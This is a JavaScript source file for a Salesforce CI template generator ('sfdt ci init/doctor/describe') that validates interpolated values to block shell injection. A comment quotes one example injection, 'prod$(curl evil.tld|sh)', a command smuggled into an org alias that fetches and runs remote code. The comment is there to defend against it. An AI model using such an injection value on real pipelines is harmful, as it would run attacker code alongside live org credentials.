import path from 'path';
import { fileURLToPath } from 'url';
import fs from 'fs-extra';
import { loadConfig } from '../lib/config.js';
import { print } from '../lib/output.js';
import { interpolate } from '../lib/prompts.js';
import { resolveExitCode } from '../lib/exit-codes.js';
import {
  DOCKER_IMAGE,
  NPX_CLI,
  ACTION_REF,
  authSecretsDoc,
  authSecretNames,
  authWarnings,
  typeWarnings,
  archivePipelineDir,
  injectBlock,
  loadPartial,
  commentBlock,
  QUALITY_RUNTIME_SETUP,
  PR_COMMENT_WIRING,
} from '../lib/ci-templates.js';
import {
  CI_PROVIDERS,
  CI_TYPES,
  AUTH_METHODS,
  RUNNERS,
  DOCKER_RUNNER_PROVIDERS,
  ACTION_RUNNER_TYPES,
} from '../lib/ci-capabilities.js';
import { detectLwcTests } from '../lib/lwc-test.js';
import { runCiDoctor, formatCiDoctorReport } from '../lib/ci-doctor.js';
import { describeCi, formatCiDescription } from '../lib/ci-describe.js';
import { emitJson, emitJsonError } from '../lib/output.js';

/**
 * Values that land in a shell command or a bare YAML scalar in the pipeline we
 * write out. `interpolate()` is a plain regex replace with no escaping, and
 * several of these default from `.sfdt/config.json` — which is committed, so it
 * arrives with whatever repository was cloned.
 *
 * The damage is not local: the generated file is committed and pushed by the
 * victim, and then runs in CI **after** the auth step, with `SFDX_AUTH_URL` or
 * JWT material live in the job. `"defaultOrg": "prod$(curl evil.tld|sh)"`
 * reaches `--org prod$(curl evil.tld|sh)` in a `run:` line.
 *
 * These are all identifiers, git refs, paths and versions — never free text — so
 * they are *validated* rather than escaped. Escaping would have to be correct
 * for two grammars at once (YAML and the shell inside it, which differ per
 * provider); a charset rule does not.
 *
 * `org` reuses the alias rule the bridge contract already enforces
 * (`ORG_ALIAS_RE` in packages/flow-core/src/bridge-contract.ts) so the CLI and
 * the bridge cannot disagree about what a valid alias is.
 */
const TEMPLATE_VALUE_RULES = {
  org: { re: /^[A-Za-z0-9@][A-Za-z0-9_.\-@]*$/, max: 80, what: 'an org alias', flag: '--org', key: 'defaultOrg' },
  branch: { re: /^[A-Za-z0-9][A-Za-z0-9._/-]*$/, max: 255, what: 'a git branch name', flag: '--branch', key: 'defaultBranch' },
  deltaBase: { re: /^[A-Za-z0-9][A-Za-z0-9._/~^-]*$/, max: 255, what: 'a git ref', flag: '--delta-base' },
  environment: { re: /^[A-Za-z0-9][A-Za-z0-9._ -]*$/, max: 255, what: 'an environment name', flag: '--environment', key: 'ci.environment' },
  scratchDef: { re: /^[A-Za-z0-9][A-Za-z0-9._/-]*$/, max: 255, what: 'a file path', flag: '--definition-file', key: 'scratch.definitionFile' },
  nodeVersion: { re: /^[0-9]+(\.[0-9]+)*$/, max: 20, what: 'a Node version', flag: '--node' },
  cron: { re: /^[-0-9*/, \t]+$/, max: 100, what: 'a cron expression', flag: '--cron' },
  snapshot: { re: /^[A-Za-z][A-Za-z0-9_]*$/, max: 80, what: 'a scratch org snapshot name', flag: '--snapshot' },
  // Salesforce API names (agent, agent test definition) and a bot version number.
  agent: { re: /^[A-Za-z][A-Za-z0-9_]*$/, max: 80, what: 'an API name', flag: '--agent' },
  spec: { re: /^[A-Za-z][A-Za-z0-9_]*$/, max: 80, what: 'an API name', flag: '--spec' },
  agentVersion: { re: /^(?:[0-9]+|YOUR_AGENT_VERSION)$/, max: 20, what: 'a version number', flag: '--agent-version' },
  // The archive folder below `logDir`. It may start with a dot (`.sfdt/logs`), never with a dash.
  archiveDir: { re: /^[A-Za-z0-9._][A-Za-z0-9._/-]*$/, max: 255, what: 'a file path', key: 'logDir' },
};

// Placeholders written into an agent-test pipeline for values not given, so the
// file still renders and the gap is impossible to miss (the run fails on them).
const AGENT_TEST_PLACEHOLDERS = {
  agent: { flag: '--agent', value: 'YOUR_AGENT_API_NAME' },
  agentVersion: { flag: '--agent-version', value: 'YOUR_AGENT_VERSION' },
  spec: { flag: '--spec', value: 'YOUR_AGENT_TEST_API_NAME' },
};

/**
 * Refuse to generate a pipeline from a value that would break out of its
 * position in the file. Throws with the offending key, the value, and where it
 * most likely came from.
 *
 * @param {Record<string, unknown>} vars Interpolation values.
 */
export function assertSafeTemplateValues(vars) {
  for (const [key, rule] of Object.entries(TEMPLATE_VALUE_RULES)) {
    const raw = vars[key];
    if (raw == null) continue;
    const value = String(raw);
    const bad =
      value.length > rule.max ||
      !rule.re.test(value) ||
      // A path rule permits `/`, so `..` has to be excluded separately.
      (rule.what === 'a file path' && value.split('/').includes('..'));
    if (bad) {
      // A value has a flag, a config key, or both.
      const inConfig = rule.key ? `\`${rule.key}\` in .sfdt/config.json` : null;
      const source = `${[rule.flag && `Set it with ${rule.flag}`, inConfig && `${rule.flag ? 'or fix' : 'Fix'} ${inConfig}`].filter(Boolean).join(', ')}.`;
      throw new Error(
        `Refusing to generate a CI pipeline: "${key}" is not ${rule.what}.\n` +
          `  value: ${JSON.stringify(value)}\n` +
          `This value is written into a shell command in the generated file, which then runs in CI ` +
          `with your org credentials, so it is restricted to a safe character set.\n  ${source}`,
      );
    }
  }
}

// CI templates ship inside the package — resolve from the module location, never
// from the user's CWD (the package-internal path rule, golden principle #8).
const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const CI_DIR = path.resolve(__dirname, '..', '..', 'scripts', 'ci');

const PROVIDERS = CI_PROVIDERS;
const TYPES = CI_TYPES;

// Where the generated file lands by default. GitHub's workflows dir holds many
// files so we write there directly; the other providers use a single top-level
// CI file owned by the user, so we emit a standalone fragment under .sfdt/ci/
// for the user to merge/include rather than risk clobbering their pipeline.
function defaultOutPath(provider, type) {
  if (provider === 'github') return path.join('.github', 'workflows', `sfdt-${type}.yml`);
  return path.join('.sfdt', 'ci', `${provider}-${type}.yml`);
}

/**
 * Render a CI template and write (or print) it. Shared by `sfdt ci init` and the
 * `sfdt monitor schedule` alias.
 *
 * @returns {Promise<{ provider, type, auth, runner, outFile?, printed?, content }>}
 */
export async function generateCi(options) {
  const provider = String(options.provider || '').toLowerCase();
  const type = String(options.type || 'monitor').toLowerCase();
  if (!PROVIDERS.includes(provider)) {
    throw new Error(`--provider must be one of: ${PROVIDERS.join(', ')}`);
  }
  if (!TYPES.includes(type)) {
    throw new Error(`--type must be one of: ${TYPES.join(', ')}`);
  }

  // Project config enriches the defaults; tolerate its absence (pre-`sfdt init`).
  let config = null;
  try {
    config = await loadConfig();
  } catch {
    // No project config yet — flags and built-in defaults still apply.
  }

  // Org alias: explicit flag → config default → placeholder (with a warning).
  let org = options.org || config?.defaultOrg;
  const orgMissing = !org;
  if (orgMissing) org = 'YOUR_ORG_ALIAS';

  // JWT is the default: it stores no refresh token, so Refresh Token Rotation
  // cannot invalidate the CI secret. sfdx-url stays available, with a warning.
  const auth = String(options.auth || config?.ci?.authMethod || 'jwt').toLowerCase();
  if (!AUTH_METHODS.includes(auth)) {
    throw new Error(`--auth must be one of: ${AUTH_METHODS.join(', ')}`);
  }
  const runner = String(options.runner || config?.ci?.runner || 'npx').toLowerCase();
  if (!RUNNERS.includes(runner)) {
    throw new Error(`--runner must be one of: ${RUNNERS.join(', ')}`);
  }
  if (runner === 'docker' && !DOCKER_RUNNER_PROVIDERS.includes(provider)) {
    throw new Error(
      `--runner docker is only supported for: ${DOCKER_RUNNER_PROVIDERS.join(', ')} ` +
        '(github/azure hosted runners use setup-node + npx; the sfdt image is documented in the template header)'
    );
  }
  if (runner === 'action') {
    if (provider !== 'github') {
      throw new Error(`--runner action is only supported for github (the composite action ${ACTION_REF})`);
    }
    if (!ACTION_RUNNER_TYPES.includes(type)) {
      throw new Error(
        `--runner action supports types: ${ACTION_RUNNER_TYPES.join(', ')} ` +
          '(scratch, agent-test and archive pipelines have steps of their own around the command — use the default runner)'
      );
    }
  }

  // Action-runner workflows are a separate template variant: one `uses:` step
  // replaces the setup/install/auth steps.
  const templateFile = runner === 'action' ? `${provider}-${type}.action.yml` : `${provider}-${type}.yml`;
  const templatePath = path.join(CI_DIR, templateFile);
  if (!(await fs.pathExists(templatePath))) {
    throw new Error(`No CI template for ${provider}/${type} at ${templatePath}`);
  }

  // @sfdt/cli needs Node >= 22.19 (a dependency of the Salesforce deploy library) — 22 is the
  // floor major, not a preference.
  const nodeVersion = options.node || '22';
  const branch = options.branch || config?.defaultBranch || 'main';
  const environment = options.environment || config?.ci?.environment || 'production';
  // Release deltas resolve the last tag at runtime; {{deltaBase}} is only the
  // no-tags-yet fallback there, so it defaults to the pre-merge commit.
  const deltaBase = options.deltaBase || (type === 'release' ? 'HEAD~1' : 'main');
  const scratchDef = options.definitionFile || config?.scratch?.definitionFile || 'config/project-scratch-def.json';
  // Agent-test pipelines name the agent version to activate and the test to run.
  const agentValues = {};
  const missing = [];
  for (const [key, { flag, value }] of Object.entries(AGENT_TEST_PLACEHOLDERS)) {
    const given = options[key];
    agentValues[key] = given != null && given !== '' ? String(given) : value;
    if (type === 'agent-test' && agentValues[key] === value) missing.push(flag);
  }

  let template = await fs.readFile(templatePath, 'utf-8');

  // Block placeholders first (indentation-aware), scalar placeholders second —
  // partials may themselves contain scalars like {{org}}.
  if (template.includes('{{authSteps}}')) {
    template = injectBlock(template, 'authSteps', await loadPartial(`${provider}-auth-${auth}`));
  }
  template = injectBlock(template, 'authSecretsDoc', authSecretsDoc(auth));
  if (template.includes('{{authInputs}}')) {
    // Action-runner templates pass secrets as `with:` inputs instead of steps.
    template = injectBlock(template, 'authInputs', await loadPartial(`action-auth-${auth}`));
  }
  if (template.includes('{{qualitySteps}}')) {
    template = injectBlock(template, 'qualitySteps', await loadPartial(`${provider}-quality`));
  }
  if (template.includes('{{qualityRuntime}}')) {
    // Code Analyzer's pmd, cpd and sfge engines need Java and its flow engine
    // needs Python. The node image has neither guaranteed; the sfdt image ships
    // both, so the docker runner needs nothing here.
    template = injectBlock(template, 'qualityRuntime', runner === 'docker' ? '' : QUALITY_RUNTIME_SETUP);
  }
  if (options.snapshot && type !== 'scratch') {
    throw new Error('--snapshot is only supported for --type scratch');
  }
  // The Salesforce CLI refuses a snapshot together with a definition file that
  // sets edition, features, orgPreferences, settingsPath, releaseVersion or
  // sourceOrg (which a standard definition file does), so a snapshot pipeline
  // passes no definition file. Naming one explicitly as well is a conflict.
  if (options.snapshot && options.definitionFile) {
    throw new Error(
      '--snapshot and --definition-file cannot be combined: the org is created from the snapshot alone (the Salesforce CLI refuses a snapshot with edition, features or settings from a definition file)',
    );
  }

  // Opt-in: Salesforce's official Code Analyzer action beside sfdt's own SARIF
  // upload. Only the GitHub deploy templates carry a quality step.
  const extraPermissions = new Set();
  if (options.codeAnalyzerAction) {
    if (!template.includes('{{codeAnalyzerActionSteps}}')) {
      throw new Error('--code-analyzer-action is only supported for --provider github --type deploy (the templates with a quality step)');
    }
    template = injectBlock(template, 'codeAnalyzerActionSteps', await loadPartial('github-code-analyzer-action'));
    // The action's pull request review needs this.
    extraPermissions.add('pull-requests: write');
  }
  template = injectBlock(template, 'codeAnalyzerActionSteps', '');

  // Opt-in: post the validation result on the PR (deploy pipelines only).
  if (options.prComment && type !== 'deploy') {
    throw new Error('--pr-comment is only supported for --type deploy');
  }
  const wiring = options.prComment ? PR_COMMENT_WIRING[provider] : null;
  template = injectBlock(template, 'prCommentDoc', wiring ? wiring.doc : '');
  template = injectBlock(template, 'prCommentEnv', wiring?.env ?? '');
  template = injectBlock(template, 'prCommentStepEnv', wiring?.env ? `env:\n  ${wiring.env}` : '');
  if (wiring && provider === 'github') extraPermissions.add('pull-requests: write');
  if (template.includes('{{cliSetup}}')) {
    // The sfdt image ships the Salesforce CLI — nothing to install per run.
    const setup = runner === 'docker' ? '' : '- npm install --global @salesforce/cli';
    template = injectBlock(template, 'cliSetup', setup);
  }
  template = injectBlock(template, 'extraPermissions', [...extraPermissions].join('\n'));
  if (template.includes('{{lwcTestSteps}}')) {
    let lwcSteps = await loadPartial(`${provider}-lwc-test`);
    const lwc = config
      ? await detectLwcTests(config._projectRoot, config.packageDirectories)
      : { detected: false };
    if (!lwc.detected) {
      lwcSteps = `# Uncomment when the project has LWC (Jest) unit tests:\n${commentBlock(lwcSteps)}`;
    }
    template = injectBlock(template, 'lwcTestSteps', lwcSteps);
  }

  const vars = {
    cron: options.cron || '0 6 * * *',
    org,
    nodeVersion,
    deltaBase,
    branch,
    environment,
    scratchDef,
    ...agentValues,
    image: runner === 'docker' ? DOCKER_IMAGE : `node:${nodeVersion}`,
    cli: runner === 'docker' ? 'sfdt' : NPX_CLI,
    actionRef: ACTION_REF,
    authMethod: auth,
    // Scratch templates authenticate the Dev Hub, everything else a target org.
    setDefaultFlag: type === 'scratch' ? '--set-default-dev-hub' : '--set-default',
    snapshot: options.snapshot || undefined,
    // An archive pipeline restores and stores the folder `sfdt audit archive` writes to.
    archiveDir: type === 'archive' ? archivePipelineDir(config) : undefined,
  };

  assertSafeTemplateValues(vars);
  // Optional, and validated above: create the scratch org from a snapshot
  // alone, or else from the project's definition file.
  vars.scratchSource = vars.snapshot ? `--snapshot ${vars.snapshot}` : `--definition-file ${vars.scratchDef}`;
  vars.prCommentFlag = options.prComment ? ' --pr-comment' : '';
  vars.prCommentArg = options.prComment ? ',"--pr-comment"' : '';
  const content = interpolate(template, vars);

  return { provider, type, auth, runner, content, orgMissing, org, missing, warnings: [...typeWarnings(type, provider), ...authWarnings(auth)] };
}

async function runCiInit(options) {
  const jsonMode = !!options.json;
  try {
    const result = await generateCi(options);
    const { provider, type, auth, content, orgMissing, missing, warnings } = result;

    if (options.print) {
      if (!jsonMode) {
        process.stdout.write(content + '\n');
        // stderr, so the printed pipeline stays clean when redirected to a file.
        for (const w of warnings) process.stderr.write(`Warning: ${w}\n`);
      } else {
        process.stdout.write(JSON.stringify({ ok: true, provider, type, printed: true, content, warnings }, null, 2) + '\n');
      }
      return;
    }

    const outFile = options.out || defaultOutPath(provider, type);
    if ((await fs.pathExists(outFile)) && !options.force) {
      throw new Error(`${outFile} already exists — pass --force to overwrite or --out to choose another path`);
    }
    await fs.ensureDir(path.dirname(outFile));
    await fs.writeFile(outFile, content, 'utf-8');

    if (jsonMode) {
      process.stdout.write(JSON.stringify({ ok: true, provider, type, outFile, warnings }, null, 2) + '\n');
    } else {
      print.success(`Wrote ${provider} ${type} CI template to ${outFile}`);
      for (const w of warnings) print.warning(w);
      if (orgMissing) print.warning('No org alias resolved — edit the placeholder YOUR_ORG_ALIAS in the file.');
      if (missing.length) {
        print.warning(`Not given: ${missing.join(', ')}. Edit the YOUR_AGENT_* placeholders in the file before it runs.`);
      }
      if (provider !== 'github') {
        print.info(`Merge this into your ${provider} pipeline configuration (it is a standalone fragment).`);
      }
      print.info(`Add the required secrets (${authSecretNames(auth)}, webhook URLs) in your CI provider settings.`);
      if (type === 'scratch') print.info('The auth secret must belong to a Dev Hub user (scratch orgs are created from it).');
      if (type === 'archive' && provider === 'azure') {
        print.info('The first run needs the pipeline variable SFDT_ARCHIVE_FIRST_RUN=true, for that one run only: see the template header.');
      }
      if (type === 'release') {
        print.info('Create the approval environment in your CI provider first — the template header explains where.');
      }
      if (type === 'agent-test') {
        print.info('Point the org at a sandbox with Agentforce, where the agent and its test are deployed — the template header explains why.');
      }
    }
  } catch (err) {
    if (jsonMode) {
      process.stdout.write(JSON.stringify({ ok: false, error: err.message }) + '\n');
    } else {
      print.error(`ci init failed: ${err.message}`);
    }
    process.exitCode = resolveExitCode(err);
  }
}

async function runCiDoctorCommand(options) {
  try {
    const auth = options.auth ? String(options.auth).toLowerCase() : undefined;
    if (auth && !AUTH_METHODS.includes(auth)) {
      throw new Error(`--auth must be one of: ${AUTH_METHODS.join(', ')}`);
    }
    const report = await runCiDoctor({ auth, cert: options.cert, login: options.login !== false });
    if (options.json) emitJson(report);
    else console.log(formatCiDoctorReport(report));
    if (!report.ok) process.exitCode = 1;
  } catch (err) {
    if (options.json) emitJsonError(err);
    else {
      print.error(`ci doctor failed: ${err.message}`);
      process.exitCode = resolveExitCode(err);
    }
  }
}

async function runCiDescribeCommand(options) {
  try {
    const description = await describeCi(process.cwd());
    if (options.json) emitJson(description);
    else console.log(formatCiDescription(description));
  } catch (err) {
    if (options.json) emitJsonError(err);
    else {
      print.error(`ci describe failed: ${err.message}`);
      process.exitCode = resolveExitCode(err);
    }
  }
}

export function registerCiCommand(program) {
  const ci = program.command('ci').description('Generate CI/CD pipeline templates (monitoring, smart deploy, release, scratch-org CI, agent test gate, evidence archive)');

  ci
    .command('init')
    .description('Generate a ready-to-use CI workflow for a provider')
    .requiredOption('--provider <name>', `CI provider: ${PROVIDERS.join(' | ')}`)
    .option('--type <type>', `Workflow type: ${TYPES.join(' | ')}`, 'monitor')
    .option('--auth <method>', `Org authentication: ${AUTH_METHODS.join(' | ')} (default: config ci.authMethod or jwt; sfdx-url warns about Refresh Token Rotation)`)
    .option('--runner <name>', `CLI runner: ${RUNNERS.join(' | ')} (docker = official sfdt image, gitlab/bitbucket; action = the ${ACTION_REF} composite action, github)`)
    .option('--cron <expr>', 'Cron schedule for monitor and archive workflows (keep archive daily)', '0 6 * * *')
    .option('--org <alias>', 'Target org alias (Dev Hub alias for --type scratch; defaults to config.defaultOrg)')
    .option('--branch <name>', 'Protected branch that triggers a release workflow (defaults to config.defaultBranch or main)')
    .option('--environment <name>', 'Approval environment for a release workflow (default: config ci.environment or production)')
    .option('--delta-base <ref>', 'Base git ref for smart-deploy delta (release: fallback when no tag exists; default HEAD~1)')
    .option('--definition-file <path>', 'Scratch org definition file for --type scratch (defaults to config scratch.definitionFile)')
    .option('--code-analyzer-action', "GitHub deploy only: also run Salesforce's official Code Analyzer action (forcedotcom/run-code-analyzer@v2: PR review, job summary, severity outputs) beside the sfdt SARIF upload")
    .option('--snapshot <name>', 'Scratch only: create the scratch org from this Dev Hub snapshot instead of the definition file (sf org create scratch --snapshot); optional')
    .option('--pr-comment', 'Deploy only: post the validation result on the pull request (sfdt deploy --smart --pr-comment), with the token wiring each provider needs')
    .option('--agent <apiName>', 'Agent API name to activate before the test, for --type agent-test')
    .option('--agent-version <n>', 'Agent version number to activate (the vN of its BotVersion), for --type agent-test')
    .option('--spec <apiName>', 'Agent test API name (AiTestingDefinition or AiEvaluationDefinition) to run, for --type agent-test')
    .option('--node <version>', 'Node.js version for the CI runner (@sfdt/cli requires >= 22.19)', '22')
    .option('--out <path>', 'Output file path (defaults to the provider convention)')
    .option('--print', 'Print to stdout instead of writing a file')
    .option('--force', 'Overwrite an existing file')
    .option('--json', 'Emit the result as JSON')
    .action((options) => runCiInit(options));

  ci
    .command('doctor')
    .description(
      'Check the CI sign-in: the stored secret still signs in; flags SFDX auth URL secrets, JWT certificate expiry, ' +
        'External Client App Dev Hub variables, the Salesforce CLI Node floor and unsigned-plugin trust prompts',
    )
    .option('--auth <method>', `Check only this auth method's secret: ${AUTH_METHODS.join(' | ')} (default: every secret found)`)
    .option('--cert <file>', 'JWT certificate (PEM) uploaded to the app: checks its expiry and that it matches SFDX_JWT_SECRET_KEY')
    .option('--no-login', 'Skip the sign-in attempt (static checks only)')
    .option('--json', 'Emit the result as JSON')
    .action((options) => runCiDoctorCommand(options));

  ci
    .command('describe')
    .description(
      "Describe the project's pipeline rules (read-only): target orgs, coverage, preflight and smart-deploy gates, " +
        'CI auth and secret names, release settings and the sfdt pipelines on disk',
    )
    .option('--json', 'Emit the result as JSON')
    .action((options) => runCiDescribeCommand(options));

  return ci;
}

// Exposed so `sfdt monitor schedule` can delegate without duplicating logic.
export { runCiInit };
